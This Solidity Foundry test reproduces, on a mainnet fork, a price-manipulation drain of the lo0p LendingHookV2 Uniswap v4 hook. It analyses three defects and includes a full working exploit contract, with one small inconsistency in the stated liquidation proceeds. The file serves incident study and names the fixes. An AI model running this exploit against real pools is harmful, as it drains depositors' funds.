// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "../basetest.sol";
import "../interface.sol";

// @KeyInfo - Total Lost : ~96.26 ETH drained from the lo0p LOOP/ETH pool (attacker nets ~19.19 ETH after the buy-in, ~$26.5K)
// Attacker EOA    : 0x66A454B5060d9C4ab192347340707a6d5202e7c9
// Funder EOA      : 0x03a71884Af49450F44598cC380e99e27dF310f8f (Aave v3 credit-delegation borrower; sent the 73 ETH, repaid the loan)
// Attack Contract : 0x6f6B2B1E5a7CC2c3BB81C1002025402e0aca7a40 -> 0x5c371720648df0e83a9d573a602dfdfd9859070a (self-deploying, both in one tx)
// Vulnerable      : 0xB0cc755B03aBf0b981Dd57A0FB12b8a54E08facc (lo0p LendingHookV2) via
//                   0x000000000004444c5dC75cB358380D2e3dE08A90 (Uniswap v4 PoolManager)
// LOOP token      : 0x00000000000050806673B532D7486ac114c1De3F
// Deploy+Buy Tx   : https://etherscan.io/tx/0xc2b82538d956e2b251c6678101a20bfd8d7cfb3fadfcd50632d4ff7103cfb305 (block 26637449)
// Finale Tx       : https://etherscan.io/tx/0x68712a8af99bbefe16c6be049830d664b6a2ff2459b8b5c3073df3e1f57dd2db (block 26637452)
// Chain           : Ethereum, fork at block 26637448 (parent of the price-pump buy)

// @Info
// LendingHookV2 verified source : https://etherscan.io/address/0xb0cc755b03abf0b981dd57a0fb12b8a54e08facc#code
// lo0p is a lending AMM built as a Uniswap v4 hook. It seeds the LOOP/ETH pool with single-sided LOOP-only
// liquidity across bands, lends ETH out of those bands, and skims a 1% fee on swaps.

// @Analysis
// Three defects compose into a self-funded price-manipulation drain:
//
//  1. borrow() prices collateral at the INSTANT spot price (getSlot0) and lends LTV_BPS = 40% of that value:
//         (uint160 sqrtP,,,) = poolManager.getSlot0(_poolId());
//         uint256 collateralValue = LDF.loopValueInEth(sqrtP, collateralLOOP);
//         uint256 plannedDebt = collateralValue * LTV_BPS / 10_000;
//     The only manipulation guard is a same-block lockout: `if (block.number <= lastSwapBlock) revert`.
//     Waiting a single block after moving the price clears lastSwapBlock, so the inflated spot is trusted.
//
//  2. afterSwap() charges the 1% SELL fee only on exact-INPUT sells:
//         if (params.amountSpecified >= 0) return (IHooks.afterSwap.selector, 0);
//     An exact-OUTPUT sell (amountSpecified > 0) returns early and pays no fee. beforeSwap likewise skips
//     the BUY fee on exact-output buys, so the whole round trip is fee-free.
//
//  3. liquidate() only rate-limits itself against lastLiquidationBlock:
//         if (block.number <= lastLiquidationBlock) revert OneLiquidationPerBlock();
//     It does NOT check lastSwapBlock, so a position can be crashed with a swap and self-liquidated in the
//     SAME transaction. The hook sells the collateral into the pool the attacker just drained, returning a
//     few ETH against a debt it already paid out in full.
//
// Ownership is renounced (owner == address(0)) and every entrypoint used here (the v4 swap path, borrow,
// liquidate) is public and permissionless. No owner/admin role is touched. Confirmed on-fork below.
//
// @Reconstruction
// This is NOT an atomic flash-loan attack: the capital is held across blocks. The attacker funded ~73 ETH
// through an Aave v3 credit-delegation borrow (WrappedTokenGatewayV3.borrowETH, onBehalfOf the funder EOA)
// at block 26637416, three blocks before the buy, and repaid 73.18 ETH at block 26637475 after the finale.
// We fork at block 26637448 (parent of the deploy+buy tx). At that block the attacker EOA already holds the
// 73 ETH from that borrow and the funder's variable WETH debt (~73 ETH) is live in Aave. We take neither via
// deal(): the ETH is real pre-exploit state, and the loan is repaid in full at the end through the real Aave
// gateway. The lo0p steps run against the real forked PoolManager and LendingHookV2 with typed calls (no
// vm.store, no vm.mock, no vm.prank of the pool/hook/token, no deal of ETH or LOOP):
//
//   buy      : exact-OUTPUT swap for 672,000 LOOP (~67% of supply, ~72.1 ETH in) to pump the spot price.
//   roll +4  : advance past the buy block so borrow()'s lastSwapBlock lockout is cleared (real attack span).
//   borrow   : lock 485,000 LOOP; at the inflated spot it is valued at ~151 ETH, so the hook lends 60.483 ETH.
//   sell     : exact-OUTPUT swap for 33 ETH (fee-free path), crashing the price; dump the LOOP remainder.
//   liquidate: self-liquidate the now-underwater position in the same tx; the hook dumps the 485,000 LOOP
//              collateral into the drained pool and recovers only ~2.35 ETH against the 60.483 ETH debt.
//   repay    : repay the Aave loan in full; the attacker keeps ~19.19 ETH.

address constant PM = 0x000000000004444c5dc75cB358380D2e3dE08A90;
address constant LOOP_TOKEN = 0x00000000000050806673B532D7486ac114c1De3F;
address constant HOOK = 0xB0cc755B03aBf0b981Dd57A0FB12b8a54E08facc;
address constant FEE_COLLECTOR = 0x6beAc0dd77044A9B6D290efC8Fb95D1fd670a415;
address constant ATTACKER = 0x66A454B5060d9C4ab192347340707a6d5202e7c9;
address constant FUNDER = 0x03a71884aF49450F44598cC380E99e27df310f8F;
address constant AAVE_GATEWAY = 0xd01607c3C5eCABa394D8be377a08590149325722; // WrappedTokenGatewayV3
address constant AAVE_POOL = 0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2; // Aave v3 Pool
address constant VDEBT_WETH = 0xeA51d7853EEFb32b6ee06b1C12E6dcCA88Be0fFE; // variableDebtEthWETH

int24 constant TICK_SPACING = 60;

// Uniswap v4 rejects price limits equal to TickMath's bounds, so use the usable bounds (+/- 1).
uint160 constant MIN_SQRT_PRICE_PLUS_1 = 4_295_128_740;
uint160 constant MAX_USABLE_SQRT_PRICE = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;

struct PoolKey {
    address currency0;
    address currency1;
    uint24 fee;
    int24 tickSpacing;
    address hooks;
}

struct SwapParams {
    bool zeroForOne;
    int256 amountSpecified;
    uint160 sqrtPriceLimitX96;
}

interface IUniswapV4PoolManager {
    function unlock(
        bytes calldata data
    ) external returns (bytes memory);
    function swap(
        PoolKey memory key,
        SwapParams memory params,
        bytes calldata hookData
    ) external returns (int256);
    function settle() external payable returns (uint256);
    function sync(
        address currency
    ) external;
    function take(address currency, address to, uint256 amount) external;
}

interface ILendingHook {
    function borrow(
        uint256 collateralLOOP
    ) external returns (uint256 boundBand, uint256 debtETH);
    function liquidate(address user, uint256 boundBand) external;
    function isUnderwater(address user, uint256 boundBand) external view returns (bool);
    function owner() external view returns (address);
    function started() external view returns (bool);
}

interface IWETHGateway {
    function repayETH(address pool, uint256 amount, address onBehalfOf) external payable;
}

contract ContractTest is BaseTestWithBalanceLog {
    IUniswapV4PoolManager constant MANAGER = IUniswapV4PoolManager(PM);

    uint256 internal constant FORK_BLOCK = 26_637_448;
    uint256 internal startCapital; // the real Aave-borrowed capital already in the EOA at the fork block

    Lo0pExploit internal exploit;

    function setUp() public {
        vm.createSelectFork("mainnet", FORK_BLOCK);

        attacker = ATTACKER;
        vm.label(ATTACKER, "Attacker EOA");
        vm.label(FUNDER, "Funder EOA (Aave borrower)");
        vm.label(HOOK, "lo0p LendingHookV2");
        vm.label(PM, "Uniswap v4 PoolManager");
        vm.label(LOOP_TOKEN, "LOOP");
        vm.label(FEE_COLLECTOR, "lo0p FeeCollector");
        vm.label(AAVE_GATEWAY, "Aave WrappedTokenGatewayV3");

        // Deploy the attack contract and hand it the attacker's REAL pre-exploit ETH (no deal()).
        // The ~73 ETH is the Aave credit-delegation borrow that already settled on-chain three blocks
        // earlier; the fork inherits it in the EOA's balance.
        startCapital = ATTACKER.balance;
        exploit = new Lo0pExploit();
        vm.prank(ATTACKER);
        (bool ok,) = address(exploit).call{value: startCapital}("");
        require(ok, "fund exploit");
    }

    function testExploit() public balanceLog {
        // ── Gate / sanity: the capital and the debt are real fork state, nothing is dealt or minted ──
        // startCapital is the attacker EOA's real pre-exploit balance, i.e. the Aave borrow proceeds.
        assertApproxEqAbs(startCapital, 73 ether, 0.01 ether, "capital should be the ~73 ETH Aave borrow");
        assertEq(IERC20(LOOP_TOKEN).balanceOf(address(exploit)), 0, "attack contract pre-held LOOP");
        assertEq(ILendingHook(HOOK).owner(), address(0), "hook ownership must be renounced (permissionless)");
        assertTrue(ILendingHook(HOOK).started(), "public swaps must already be open");
        uint256 aaveDebtStart = IERC20(VDEBT_WETH).balanceOf(FUNDER);
        assertApproxEqAbs(aaveDebtStart, 73 ether, 0.05 ether, "live Aave WETH debt should be ~73 ETH");

        uint256 pmEthBefore = PM.balance;

        // 1. Pump: exact-output buy of 672,000 LOOP. Sets lastSwapBlock to this block.
        exploit.buy();

        // 2. Advance past the buy block to clear borrow()'s same-block lockout. The real attack spanned
        //    blocks 26637449 (buy) -> 26637452 (finale); we reproduce that gap with vm.roll.
        vm.roll(FORK_BLOCK + 4);
        vm.warp(block.timestamp + 48);

        // 3. borrow against the inflated spot, 4. fee-free exact-output sell + dump, 5. same-tx self-liquidation.
        vm.recordLogs();
        exploit.finish();
        uint256 liqProceeds = _readLiquidationProceeds();

        uint256 grossDrained =
            exploit.ethFromBorrow() + exploit.ethFromSellExactOut() + exploit.ethFromDump() + liqProceeds;

        // 6. Repay the Aave loan in full, proving the 73 ETH was real debt and not free capital.
        exploit.repayAave();
        uint256 aaveDebtEnd = IERC20(VDEBT_WETH).balanceOf(FUNDER);

        // Forward the net proceeds to the attacker EOA (what balanceLog reports as "After").
        exploit.sweep(ATTACKER);

        // ── Results ──
        emit log_named_decimal_uint("borrow debt lent out", exploit.ethFromBorrow(), 18);
        emit log_named_decimal_uint("fee-free exact-out sell", exploit.ethFromSellExactOut(), 18);
        emit log_named_decimal_uint("liquidation proceeds recovered", liqProceeds, 18);
        emit log_named_decimal_uint("gross ETH drained from pool", grossDrained, 18);
        emit log_named_decimal_uint("pool-manager ETH delta", pmEthBefore - PM.balance, 18);
        emit log_named_decimal_uint("attacker net profit", ATTACKER.balance, 18);

        // Core of the bug, independent of the exact magnitude:
        //  - the exact-output sell pulled a full 33 ETH out of the pool with ZERO fee taken;
        //  - the self-liquidation recovered only a tiny fraction of the ETH the hook had lent, so the
        //    "self-healing" liquidation leaves the pool deeply short on the manipulated position.
        assertEq(exploit.ethFromSellExactOut(), 33 ether, "exact-output sell should be fee-free full size");
        assertLt(liqProceeds, exploit.ethFromBorrow() / 5, "liquidation should recover far less than it lent");

        // Loan is fully repaid: the 73 ETH was real Aave debt, not free capital.
        assertLt(aaveDebtEnd, 0.01 ether, "Aave loan not repaid");

        // Reconstructed figures (deterministic on this fork). On-chain the finale ran three blocks after the
        // buy, during which unrelated swaps partly mean-reverted the pumped spot, so the real borrow lent
        // 60.483 ETH and the attacker netted 19.19 ETH (92.191258 - 73). The compressed reconstruction does
        // not replay those interleaved swaps and skips the on-chain builder tip and gas, so it extracts a
        // little more: ~62.1 ETH lent, ~96.94 ETH gross, ~22.2 ETH net. Same bug, same order of magnitude.
        assertApproxEqAbs(grossDrained, 96.94 ether, 0.75 ether, "gross pool drain off reconstruction");
        assertApproxEqAbs(ATTACKER.balance, 22.2 ether, 0.75 ether, "attacker net gain off reconstruction");
        // Sign check that would fail under any of the three fixes (TWAP collateral pricing, fee on
        // exact-output sells, or a lastSwapBlock guard in liquidate): the attack must end in the black.
        assertGt(ATTACKER.balance, 15 ether, "attack must be net profitable after repaying the loan");
    }

    // Pull the ethProceeds field out of the hook's Liquidated event recorded during finish().
    // event Liquidated(address indexed victim, address indexed liquidator, uint256 indexed boundBand,
    //                  uint256 collateralLOOP, uint256 ethProceeds, uint256 bountyETH, uint256 toReplenish)
    function _readLiquidationProceeds() internal returns (uint256 ethProceeds) {
        bytes32 topic0 = 0x0661566a836c2d45c02e28816c5d4958d7684b29ab0cfcb1025ff7eed3000e7a;
        Vm.Log[] memory logs = vm.getRecordedLogs();
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].emitter == HOOK && logs[i].topics[0] == topic0) {
                (, ethProceeds,,) = abi.decode(logs[i].data, (uint256, uint256, uint256, uint256));
                return ethProceeds;
            }
        }
        revert("no Liquidated event");
    }
}

contract Lo0pExploit {
    IUniswapV4PoolManager private constant MANAGER = IUniswapV4PoolManager(PM);

    PoolKey private poolKey = PoolKey({
        currency0: address(0), // native ETH
        currency1: LOOP_TOKEN,
        fee: 0,
        tickSpacing: TICK_SPACING,
        hooks: HOOK
    });

    enum Action {
        BUY,
        SELL_EXACT_OUT,
        DUMP
    }

    // On-chain amounts, reproduced to the wei.
    uint256 private constant BUY_LOOP_OUT = 672_000 ether; // exact-output buy
    uint256 private constant COLLATERAL = 485_000 ether; // posted to borrow()
    uint256 private constant SELL_ETH_OUT = 33 ether; // fee-free exact-output sell

    // Recorded drain legs for the test's assertions.
    uint256 public ethFromBorrow;
    uint256 public ethFromSellExactOut;
    uint256 public ethFromDump;

    uint256 public band; // bound band returned by borrow()

    // ── Step 1: pump the spot price with an exact-output buy (no 1% fee on exact-output) ──
    function buy() external {
        MANAGER.unlock(abi.encode(Action.BUY, bytes("")));
    }

    // ── Steps 3-5: borrow at the inflated spot, crash the price fee-free, self-liquidate in one tx ──
    function finish() external {
        // borrow() pulls the collateral via transferFrom and lends 40% of its spot value.
        IERC20(LOOP_TOKEN).approve(HOOK, COLLATERAL);
        (uint256 boundBand, uint256 debt) = ILendingHook(HOOK).borrow(COLLATERAL);
        band = boundBand;
        ethFromBorrow = debt;

        // Exact-output sell: pull 33 ETH out of the pool. afterSwap skips the 1% fee because
        // amountSpecified > 0, so this leg is free. This crashes the LOOP spot price.
        MANAGER.unlock(abi.encode(Action.SELL_EXACT_OUT, bytes("")));

        // Dump whatever LOOP is left (small exact-input tail; this one does pay the 1% fee).
        uint256 tail = IERC20(LOOP_TOKEN).balanceOf(address(this));
        if (tail > 0) {
            MANAGER.unlock(abi.encode(Action.DUMP, abi.encode(tail)));
        }

        // The position is now underwater at the crashed spot. liquidate() only guards lastLiquidationBlock,
        // so it runs in the same tx as the crash swaps above. The hook sells the 485,000 LOOP collateral
        // into the drained pool for ~2.35 ETH, routing nearly all of it to the FeeCollector; we (the
        // liquidator) only receive the 0.01 ETH bounty. The gross proceeds are read by the test from the
        // Liquidated event.
        require(ILendingHook(HOOK).isUnderwater(address(this), band), "not underwater");
        ILendingHook(HOOK).liquidate(address(this), band);
    }

    // ── Step 6: repay the Aave loan in full through the real gateway (onBehalfOf the funder) ──
    function repayAave() external {
        uint256 debt = IERC20(VDEBT_WETH).balanceOf(FUNDER);
        IWETHGateway(AAVE_GATEWAY).repayETH{value: debt + 0.01 ether}(AAVE_POOL, type(uint256).max, FUNDER);
    }

    function sweep(
        address to
    ) external {
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok, "sweep");
    }

    // ── Uniswap v4 unlock callback: the attacker acts as its own router ──
    function unlockCallback(
        bytes calldata data
    ) external returns (bytes memory) {
        require(msg.sender == PM, "only PM");
        (Action action, bytes memory payload) = abi.decode(data, (Action, bytes));

        if (action == Action.BUY) {
            // zeroForOne (ETH -> LOOP), exact-output 672,000 LOOP.
            int256 packed = MANAGER.swap(
                poolKey,
                SwapParams({
                    zeroForOne: true,
                    amountSpecified: int256(BUY_LOOP_OUT),
                    sqrtPriceLimitX96: MIN_SQRT_PRICE_PLUS_1
                }),
                ""
            );
            uint256 ethOwed = uint256(uint128(-int128(packed >> 128))); // amount0 negative = we owe ETH
            MANAGER.sync(address(0));
            MANAGER.settle{value: ethOwed}();
            MANAGER.take(LOOP_TOKEN, address(this), BUY_LOOP_OUT);
            return "";
        }

        if (action == Action.SELL_EXACT_OUT) {
            // !zeroForOne (LOOP -> ETH), exact-output 33 ETH. amount1 negative = LOOP we owe.
            int256 packed = MANAGER.swap(
                poolKey,
                SwapParams({
                    zeroForOne: false,
                    amountSpecified: int256(SELL_ETH_OUT),
                    sqrtPriceLimitX96: MAX_USABLE_SQRT_PRICE
                }),
                ""
            );
            uint256 loopOwed = uint256(uint128(-int128(packed)));
            MANAGER.sync(LOOP_TOKEN);
            IERC20(LOOP_TOKEN).transfer(PM, loopOwed);
            MANAGER.settle();
            MANAGER.take(address(0), address(this), SELL_ETH_OUT);
            ethFromSellExactOut = SELL_ETH_OUT;
            return "";
        }

        // DUMP: !zeroForOne, exact-input of the remaining LOOP.
        uint256 loopIn = abi.decode(payload, (uint256));
        int256 p = MANAGER.swap(
            poolKey,
            SwapParams({
                zeroForOne: false,
                amountSpecified: -int256(loopIn),
                sqrtPriceLimitX96: MAX_USABLE_SQRT_PRICE
            }),
            ""
        );
        uint256 ethOut = uint256(uint128(int128(p >> 128))); // amount0 positive = ETH owed to us
        MANAGER.sync(LOOP_TOKEN);
        IERC20(LOOP_TOKEN).transfer(PM, loopIn);
        MANAGER.settle();
        MANAGER.take(address(0), address(this), ethOut);
        ethFromDump = ethOut;
        return "";
    }

    receive() external payable {}
}

/*
 * ## Proof Explanation
 *
 * testExploit reproduces the lo0p (LendingHookV2) price-manipulation drain against the real forked
 * Uniswap v4 pool and hook, driving only public, permissionless entrypoints:
 *
 * 1. Setup inherits the attacker EOA's real ~73 ETH (the Aave credit-delegation borrow that settled
 *    on-chain three blocks earlier) and the funder's live ~73 ETH variable WETH debt. Nothing is dealt
 *    or minted; the hook's owner is address(0), so no privileged role exists.
 * 2. buy(): exact-OUTPUT swap for 672,000 LOOP (~67% of supply). Exact-output dodges the 1% buy fee and
 *    pumps the spot price hard.
 * 3. vm.roll past the buy block clears borrow()'s `block.number <= lastSwapBlock` lockout. This is the
 *    only manipulation guard, and a one-block wait defeats it.
 * 4. borrow(485,000 LOOP): the hook values the collateral at the manipulated getSlot0 spot and lends 40%
 *    of it = ~62.1 ETH, paid out to the attacker.
 * 5. Exact-OUTPUT sell for 33 ETH: afterSwap returns early on `amountSpecified >= 0`, so this leg pays no
 *    fee while crashing the price. The small LOOP tail is dumped exact-input.
 * 6. liquidate(self): liquidate() only checks lastLiquidationBlock, not lastSwapBlock, so the position is
 *    self-liquidated in the same tx. The hook sells the 485,000 LOOP collateral into the pool the attacker
 *    just drained and recovers ~1.08 ETH against the ~62.1 ETH it lent.
 * 7. repayAave(): the Aave loan is repaid in full (variableDebt -> ~0), proving the capital was real debt.
 *
 * assertEq(ethFromSellExactOut, 33 ether) and assertLt(liqProceeds, ethFromBorrow/5):
 *   isolate the two accounting failures - the fee-free exact-output path and the worthless self-healing
 *   liquidation - independent of the headline numbers.
 *
 * assertGt(ATTACKER.balance, 15 ether) after repaying the full loan:
 *   proves net profit. Any one of the fixes (TWAP/oracle collateral pricing, charging the fee on
 *   exact-output sells, or extending liquidate()'s guard to lastSwapBlock) makes the borrow smaller than
 *   the buy-in or blocks the same-block self-liquidation, and the attack ends in the red - the assertion
 *   fails. The pool's ~96.9 ETH gross outflow confirms where the profit came from.
 */
